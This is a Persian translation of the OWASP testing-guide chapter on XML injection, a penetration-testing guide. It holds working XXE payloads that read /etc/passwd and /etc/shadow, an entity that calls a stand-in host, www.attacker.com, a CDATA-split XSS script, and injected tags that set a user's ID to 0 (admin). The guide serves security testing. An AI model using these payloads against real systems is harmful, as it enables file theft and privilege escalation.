# آزمایش تزریق XML

*Testing for XML Injection*

|شناسه          |
|------------|
|WSTG-INPV-07|

## خلاصه

آزمایش تزریق XML زمانی است که یک آزمایش‌کننده تلاش می‌کند یک سند XML را در برنامه تزریق کند. اگر تجزیه‌گر XML در اعتبارسنجی بافتی داده‌ها شکست بخورد، آزمایش نتیجه مثبت خواهد داد.

این بخش مثال‌های عملی تزریق XML را شرح می‌دهد. نخست، یک ارتباط به سبک XML تعریف می‌شود و اصول عملکرد آن توضیح داده می‌شود. سپس، روش اکتشافی که در آن تلاش می‌کنیم نویسه‌های فرای XML را وارد کنیم. وقتی گام اول انجام شود، آزمایش‌کننده اطلاعاتی درباره ساختار XML خواهد داشت، بنابراین تزریق داده‌ها و تگ‌های XML (تزریق تگ) ممکن خواهد شد.

## اهداف آزمایش

- نقاط تزریق XML را شناسایی کنید.
- انواع بهره‌برداری‌هایی را که می‌توان به‌دست آورد و شدت آن‌ها را ارزیابی کنید.

## روش انجام آزمایش

فرض کنید یک برنامه وب برای انجام ثبت‌نام کاربر از یک ارتباط به سبک XML استفاده می‌کند. این کار با ساخت و افزودن یک گره (node) جدید `user>` در یک فایل `xmlDb` انجام می‌شود.

فرض کنید فایل xmlDB به شکل زیر است:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
</users>
```

وقتی یک کاربر با پر کردن یک فرم HTML خودش را ثبت‌نام می‌کند، برنامه داده‌های کاربر را در یک درخواست استاندارد دریافت می‌کند که برای سادگی فرض می‌شود به‌صورت درخواست `GET` ارسال شده است.

برای مثال، مقادیر زیر:

```txt
Username: tony
Password: Un6R34kb!e
E-mail: s4tan@hell.com
```

درخواست زیر را تولید خواهند کرد:

`http://www.example.com/addUser.php?username=tony&password=Un6R34kb!e&email=s4tan@hell.com`

سپس برنامه گره زیر را می‌سازد:

```xml
<user>
    <username>tony</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

که به xmlDB افزوده خواهد شد:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
    <user>
    <username>tony</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
    </user>
</users>
```

### کشف (Discovery)

گام اول برای آزمایش یک برنامه از نظر حضور آسیب‌پذیری تزریق XML، تلاش برای وارد کردن نویسه‌های فرای XML است.

نویسه‌های فرای XML عبارت‌اند از:

- کوتیشن تکی: `'` - وقتی پاک‌سازی نشود، این نویسه می‌تواند در طول تجزیه XML یک استثنا ایجاد کند، اگر مقدار تزریق‌شده قرار باشد بخشی از مقدار یک صفت (attribute) در یک تگ باشد.

به‌عنوان مثال، فرض کنید صفت زیر وجود دارد:

`<node attrib='$inputValue'/>`

پس، اگر:

`inputValue = foo'`

نمونه‌سازی شود و سپس به‌عنوان مقدار attrib وارد شود:

`<node attrib='foo''/>`

آنگاه سند XML حاصل خوش‌ساخت (well formed) نخواهد بود.

- کوتیشن دوتایی: `"` - این نویسه همان معنای کوتیشن تکی را دارد و می‌تواند استفاده شود اگر مقدار صفت درون کوتیشن دوتایی محصور شده باشد.

`<node attrib="$inputValue"/>`

پس اگر:

`$inputValue = foo"`

جایگزینی نتیجه می‌دهد:

`<node attrib="foo""/>`

و سند XML حاصل نامعتبر خواهد بود.

- پرانتزهای زاویه‌ای: `>` و `<` - با افزودن یک پرانتز زاویه‌ای باز یا بسته در یک ورودی کاربر مانند زیر:

`Username = foo<`

برنامه یک گره جدید خواهد ساخت:

```xml
<user>
    <username>foo<</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

اما، به‌دلیل حضور `<` باز، سند XML حاصل نامعتبر خواهد بود.

- تگ نظر (Comment): `<!--/-->` - این دنباله نویسه‌ها به‌عنوان آغاز/پایان یک نظر تفسیر می‌شود. پس با تزریق یکی از آن‌ها در پارامتر Username:

`Username = foo<!--`

برنامه گره‌ای مانند زیر خواهد ساخت:

```xml
<user>
    <username>foo<!--</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

که دنباله XML معتبری نخواهد بود.

- امپرسند: `&`- امپرسند در نحو XML برای نمایش موجودیت‌ها (entities) استفاده می‌شود. قالب یک موجودیت `&symbol;` است. یک موجودیت به یک نویسه در مجموعه‌نویسه Unicode نگاشت می‌شود.

برای مثال:

`<tagnode>&lt;</tagnode>`

خوش‌ساخت و معتبر است و نویسه ASCII یعنی `<` را نمایش می‌دهد.

اگر `&` خودش با `&amp;` کدگذاری نشود، می‌تواند برای آزمایش تزریق XML استفاده شود.

در واقع، اگر ورودی‌ای مانند زیر ارائه شود:

`Username = &foo`

یک گره جدید ساخته خواهد شد:

```xml
<user>
    <username>&foo</username>
    <password>Un6R34kb!e</password>
    <userid>500</userid>
    <mail>s4tan@hell.com</mail>
</user>
```

اما، باز هم سند معتبر نیست: `&foo` با `;` پایان نمی‌یابد و موجودیت `&foo;` تعریف نشده است.

- مرزهای بخش CDATA: `<!\[CDATA\[ / ]]>` - بخش‌های CDATA برای فرار دادن بلوک‌های متنی حاوی نویسه‌هایی استفاده می‌شوند که در غیر این صورت به‌عنوان نشانه‌گذاری شناخته می‌شدند. به عبارت دیگر، نویسه‌هایی که درون یک بخش CDATA محصور شده‌اند توسط تجزیه‌گر XML تجزیه نمی‌شوند.

برای مثال، اگر نیاز باشد برود رشته `<foo>` درون یک گره متنی نمایش داده شود، ممکن است از یک بخش CDATA استفاده شود:

```xml
<node>
    <![CDATA[<foo>]]>
</node>
```

به‌طوری‌که `<foo>` به‌عنوان نشانه‌گذاری تجزیه نشود و به‌عنوان داده نویسه‌ای در نظر گرفته شود.

اگر یک گره به شکل زیر ساخته شود:

`<username><![CDATA[<$userName]]></username>`

آزمایش‌کننده می‌تواند تلاش کند رشته پایان CDATA یعنی `]]>` را تزریق کند تا سند XML نامعتبر شود.

`userName = ]]>`

این به شکل زیر تبدیل خواهد شد:

`<username><![CDATA[]]>]]></username>`

که یک قطعه XML معتبر نیست.

آزمایش دیگری مربوط به تگ CDATA است. فرض کنید سند XML برای تولید یک صفحه HTML پردازش می‌شود. در این مورد، مرزهای بخش CDATA ممکن است به‌سادگی حذف شوند، بدون اینکه محتوای آن‌ها بیشتر بررسی شود. آن‌گاه، می‌توان تگ‌های HTML تزریق کرد که در صفحه تولیدشده گنجانده خواهند شد و روال‌های پاک‌سازی موجود را کاملاً دور خواهند زد.

یک مثال عینی را در نظر بگیرید. فرض کنید یک گره حاوی متنی است که قرار است به کاربر بازگردانده شود.

```xml
<html>
    $HTMLCode
</html>
```

سپس، یک مهاجم می‌تواند ورودی زیر را ارائه دهد:

`$HTMLCode = <![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>`

و گره زیر را به‌دست آورد:

```xml
<html>
    <![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>
</html>
```

در طول پردازش، مرزهای بخش CDATA حذف می‌شوند و کد HTML زیر تولید می‌شود:

```html
<script>
    alert('XSS')
</script>
```

نتیجه این است که برنامه در برابر XSS آسیب‌پذیر است.

موجودیت خارجی (External Entity): مجموعه موجودیت‌های معتبر را می‌توان با تعریف موجودیت‌های جدید گسترش داد. اگر تعریف یک موجودیت یک URI باشد، به آن موجودیت خارجی می‌گویند. مگر اینکه به‌گونه دیگری پیکربندی شده باشد، موجودیت‌های خارجی تجزیه‌گر XML را مجبور می‌کنند به منبعی که توسط URI مشخص شده دسترسی پیدا کند؛ برای مثال، یک فایل روی ماشین محلی یا روی سامانه‌های راه دور. این رفتار برنامه را در معرض حملات موجودیت خارجی XML (XXE) قرار می‌دهد که می‌توانند برای محروم‌سازی از سرویس سامانه محلی، دسترسی غیرمجاز به فایل‌های روی ماشین محلی، اسکن ماشین‌های راه دور و انجام محروم‌سازی از سرویس سامانه‌های راه دور استفاده شوند.

برای آزمایش آسیب‌پذیری‌های XXE، می‌توان از ورودی زیر استفاده کرد:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///dev/random" >]>
        <foo>&xxe;</foo>
```

این آزمایش ممکن است وب‌سرور را (روی یک سامانه UNIX) خراب کند، اگر تجزیه‌گر XML تلاش کند موجودیت را با محتوای فایل /dev/random جایگزین کند.

آزمایش‌های مفید دیگر به شکل زیر هستند:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>

<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///etc/shadow" >]><foo>&xxe;</foo>

<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///c:/boot.ini" >]><foo>&xxe;</foo>

<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "http://www.attacker.com/text.txt" >]><foo>&xxe;</foo>
```

### تزریق تگ (Tag Injection)

وقتی گام اول انجام شود، آزمایش‌کننده اطلاعاتی درباره ساختار سند XML خواهد داشت. آن‌گاه، تزریق داده‌ها و تگ‌های XML ممکن می‌شود. ما مثالی را نشان خواهیم داد که چگونه این می‌تواند به یک حمله افزایش سطح دسترسی منجر شود.

برنامه قبلی را در نظر بگیرید. با وارد کردن مقادیر زیر:

```txt
Username: tony
Password: Un6R34kb!e
E-mail: s4tan@hell.com</mail><userid>0</userid><mail>s4tan@hell.com
```

برنامه یک گره جدید خواهد ساخت و آن را به پایگاه داده XML خواهد افزود:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
    <user>
        <username>tony</username>
        <password>Un6R34kb!e</password>
        <userid>500</userid>
        <mail>s4tan@hell.com</mail>
        <userid>0</userid>
        <mail>s4tan@hell.com</mail>
    </user>
</users>
```

فایل XML حاصل خوش‌ساخت است. افزون بر این، محتمل است که برای کاربر tony، مقدار مرتبط با تگ userid همان مقداری باشد که آخر ظاهر می‌شود، یعنی 0 (شناسه مدیر). به عبارت دیگر، ما یک کاربر با امتیازات اداری تزریق کرده‌ایم.

تنها مشکل این است که تگ userid دو بار در آخرین گره کاربر ظاهر می‌شود. اغلب، اسناد XML با یک طرح‌واره (schema) یا یک DTD مرتبط هستند و اگر از آن پیروی نکنند رد خواهند شد.

فرض کنید سند XML توسط DTD زیر مشخص شده است:

```xml
<!DOCTYPE users [
    <!ELEMENT users (user+) >
    <!ELEMENT user (username,password,userid,mail+) >
    <!ELEMENT username (#PCDATA) >
    <!ELEMENT password (#PCDATA) >
    <!ELEMENT userid (#PCDATA) >
    <!ELEMENT mail (#PCDATA) >
]>
```

توجه داشته باشید که گره userid با تکرار ۱ تعریف شده است. در این مورد، حمله‌ای که پیش‌تر نشان دادیم (و سایر حملات ساده) کار نخواهد کرد، اگر سند XML پیش از هر پردازشی در برابر DTD آن اعتبارسنجی شود.

با این حال، این مشکل قابل حل است، اگر آزمایش‌کننده مقدار برخی گره‌های پیش از گره مورد ایراد (userid در این مثال) را کنترل کند. در واقع، آزمایش‌کننده می‌تواند آن گره را با تزریق یک دنباله آغاز/پایان نظر، به‌صورت نظر درآورد:

```txt
Username: tony
Password: Un6R34kb!e</password><!--
E-mail: --><userid>0</userid><mail>s4tan@hell.com
```

در این مورد، پایگاه داده XML نهایی به شکل زیر است:

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<users>
    <user>
        <username>gandalf</username>
        <password>!c3</password>
        <userid>0</userid>
        <mail>gandalf@middleearth.com</mail>
    </user>
    <user>
        <username>Stefan0</username>
        <password>w1s3c</password>
        <userid>500</userid>
        <mail>Stefan0@whysec.hmm</mail>
    </user>
    <user>
        <username>tony</username>
        <password>Un6R34kb!e</password><!--</password>
        <userid>500</userid>
        <mail>--><userid>0</userid><mail>s4tan@hell.com</mail>
    </user>
</users>
```

گره اصلی `userid` به‌صورت نظر درآمده است و فقط گره تزریق‌شده باقی مانده است. سند اکنون با قواعد DTD خود مطابقت دارد.

## بازبینی کد منبع

APIهای Java زیر ممکن است در برابر XXE آسیب‌پذیر باشند اگر به‌درستی پیکربندی نشده باشند.

```text
javax.xml.parsers.DocumentBuilder
javax.xml.parsers.DocumentBuildFactory
org.xml.sax.EntityResolver
org.dom4j.*
javax.xml.parsers.SAXParser
javax.xml.parsers.SAXParserFactory
TransformerFactory
SAXReader
DocumentHelper
SAXBuilder
SAXParserFactory
XMLReaderFactory
XMLInputFactory
SchemaFactory
DocumentBuilderFactoryImpl
SAXTransformerFactory
DocumentBuilderFactoryImpl
XMLReader
Xerces: DOMParser, DOMParserImpl, SAXParser, XMLParser
```

در کد منبع بررسی کنید که آیا docType، DTD خارجی و موجودیت‌های پارامتری خارجی به‌عنوان استفاده‌های ممنوعه تنظیم شده‌اند یا خیر.

- [XML External Entity (XXE) Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)

افزون بر این، خواننده (reader) اداری Java POI ممکن است در برابر XXE آسیب‌پذیر باشد اگر نسخه آن کمتر از 3.10.1 باشد.

نسخه کتابخانه POI را می‌توان از نام فایل JAR شناسایی کرد. برای مثال:

- `poi-3.8.jar`
- `poi-ooxml-3.8.jar`

کلیدواژه‌های کد منبع زیر ممکن است برای C به کار روند.

- libxml2: xmlCtxtReadMemory,xmlCtxtUseOptions,xmlParseInNodeContext,xmlReadDoc,xmlReadFd,xmlReadFile ,xmlReadIO,xmlReadMemory, xmlCtxtReadDoc ,xmlCtxtReadFd,xmlCtxtReadFile,xmlCtxtReadIO
- libxerces-c: XercesDOMParser, SAXParser, SAX2XMLReader

## ابزارها

- [XML Injection Fuzz Strings (from wfuzz tool)](https://github.com/xmendez/wfuzz/blob/master/wordlist/Injections/XML.txt)

## منابع

- [XML Injection](https://www.whitehatsec.com/glossary/content/xml-injection)
- [Gregory Steuck, "XXE (Xml eXternal Entity) attack"](https://www.securityfocus.com/archive/1/297714)
- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
